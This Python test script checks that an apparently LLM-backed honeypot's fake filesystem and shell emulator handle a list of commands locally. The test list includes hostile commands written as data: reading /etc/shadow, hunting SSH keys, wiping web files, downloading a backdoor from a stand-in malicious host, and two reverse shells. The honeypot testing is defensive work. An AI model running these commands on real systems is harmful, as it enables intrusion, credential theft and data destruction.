#!/usr/bin/env python3
"""
Test script to verify all dataset commands are handled by the fake filesystem
and shell emulator without falling back to LLM.
"""
import sys
import os
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from honeypot_core import FakeFilesystem, ShellEmulator

def main():
    fs = FakeFilesystem()
    shell = ShellEmulator(fs)

    # All unique commands from both datasets (terminal_700.jsonl + generated_dataset_30k_clean.jsonl)
    test_commands = [
        # === From generated_dataset_30k_clean.jsonl ===
        "cat /etc/os-release",
        "cat /etc/passwd",
        "cat /etc/services",
        "cat /etc/shadow",
        "cat /var/lib/dpkg/status",
        "cat /var/log/syslog",
        "date",
        "df -h",
        "echo 'hello'",
        "export HISTFILE=/dev/null",
        "find / -name id_rsa 2>/dev/null",
        "find / -perm -4000 2>/dev/null",
        "find /usr -type d | head -n 50",
        "free -h",
        "grep 'root' /etc/passwd",
        "history -c",
        "id",
        "ifconfig",
        "ip addr",
        "ls -la",
        "ls -la /etc",
        "ls -la /usr/bin",
        "lsof | head -n 50",
        "ls /root",
        "ls -R /var/log",
        "ls /tmp",
        "ls /var/log",
        "netstat -an",
        "netstat -tuln",
        "ps aux",
        "ps aux | head",
        "pwd",
        "rm -rf /var/www/html/*",
        "ss -tuln",
        "top -b -n 1",
        "top -b -n 1 | head",
        "touch /tmp/pwned",
        "uname -a",
        "uptime",
        "w",
        "wget http://malicious.site/backdoor -O /tmp/backdoor",
        "whoami",
        # === From terminal_700.jsonl ===
        "apt install git",
        "apt install nginx",
        "apt install curl",
        "apt install python3",
        "cal",
        "cat info.log",       # relative path
        "cat config.yaml",
        "cat data.csv",
        "cat index.html",
        "cat main.py",
        "cat notes.txt",
        "cat app.js",
        "cd Documents",
        "cd src",
        "cd Downloads",
        "cd Desktop",
        "cd bin",
        "cd lib",
        "cd Videos",
        "cd Music",
        "echo 'hello' > info.log",
        "echo 'hello' > main.py",
        "echo 'hello' > index.html",
        "echo 'hello' > app.js",
        "echo 'hello' > config.yaml",
        "echo 'hello' > data.csv",
        "echo 'hello' > notes.txt",
        "git status",
        "git log",
        "hostname",
        "ls",
        "ls bin",
        "ls Desktop",
        "ls Documents",
        "ls Downloads",
        "ls lib",
        "ls Music",
        "ls src",
        "ls Videos",
        "lsblk",
        "mkdir Projects",
        "mount",
        "pip install python3",
        "pip install curl",
        "pip install nginx",
        "pip install git",
        "ps aux",
        "rm main.py",
        "rm index.html",
        "rm app.js",
        "rm info.log",
        "rm config.yaml",
        "rm data.csv",
        "rm notes.txt",
        "top",
        "uname -a",
        "uptime",
        "whoami",
        # === Additional edge cases ===
        "ls -la /var/log",
        "find / -name id_rsa",
        "bash -i >& /dev/tcp/10.0.0.1/8080 0>&1",
        "nc -e /bin/bash 10.10.10.10 4444",
        "which python3",
        "which ls",
        "file /bin/bash",
    ]

    passed = 0
    failed = 0
    llm_fallback = 0
    errors = []

    print("=" * 70)
    print("HONEYPOT FAKE FILESYSTEM VERIFICATION")
    print("=" * 70)

    for cmd in test_commands:
        try:
            # Reset FS for each command to avoid state issues
            fs_test = FakeFilesystem()
            shell_test = ShellEmulator(fs_test)
            output, handled = shell_test.handle_command(cmd)
            
            if not handled:
                llm_fallback += 1
                errors.append(f"  LLM FALLBACK: {cmd}")
                print(f"  [FALLBACK] {cmd}")
            elif "No such file or directory" in output and cmd not in [
                "rm main.py", "rm index.html", "rm app.js", "rm info.log",
                "rm config.yaml", "rm data.csv", "rm notes.txt",
                "cat info.log", "cat config.yaml", "cat data.csv",
                "cat index.html", "cat main.py", "cat notes.txt", "cat app.js",
            ]:
                failed += 1
                errors.append(f"  NOT FOUND: {cmd} -> {output[:100]}")
                print(f"  [FAIL] {cmd}")
                print(f"         Output: {output[:100]}")
            else:
                passed += 1
                # Show abbreviated output for key commands
                if cmd in ["ls -R /var/log", "ls -la /etc", "find / -name id_rsa",
                          "grep 'root' /etc/passwd", "netstat -tuln", "ps aux"]:
                    out_preview = output[:150].replace('\n', '\\n') if output else "(empty)"
                    print(f"  [PASS] {cmd}")
                    print(f"         Output: {out_preview}...")
                else:
                    print(f"  [PASS] {cmd}")
        except Exception as e:
            failed += 1
            errors.append(f"  ERROR: {cmd} -> {str(e)}")
            print(f"  [ERROR] {cmd}: {e}")

    print("\n" + "=" * 70)
    print(f"RESULTS: {passed} passed, {failed} failed, {llm_fallback} LLM fallback")
    print(f"Total: {len(test_commands)} commands tested")
    print("=" * 70)

    if errors:
        print("\nFailed/Fallback commands:")
        for e in errors:
            print(e)
    
    if failed == 0 and llm_fallback == 0:
        print("\n✅ ALL COMMANDS HANDLED LOCALLY - No LLM fallback needed!")
    
    return 0 if (failed == 0 and llm_fallback == 0) else 1


if __name__ == "__main__":
    sys.exit(main())
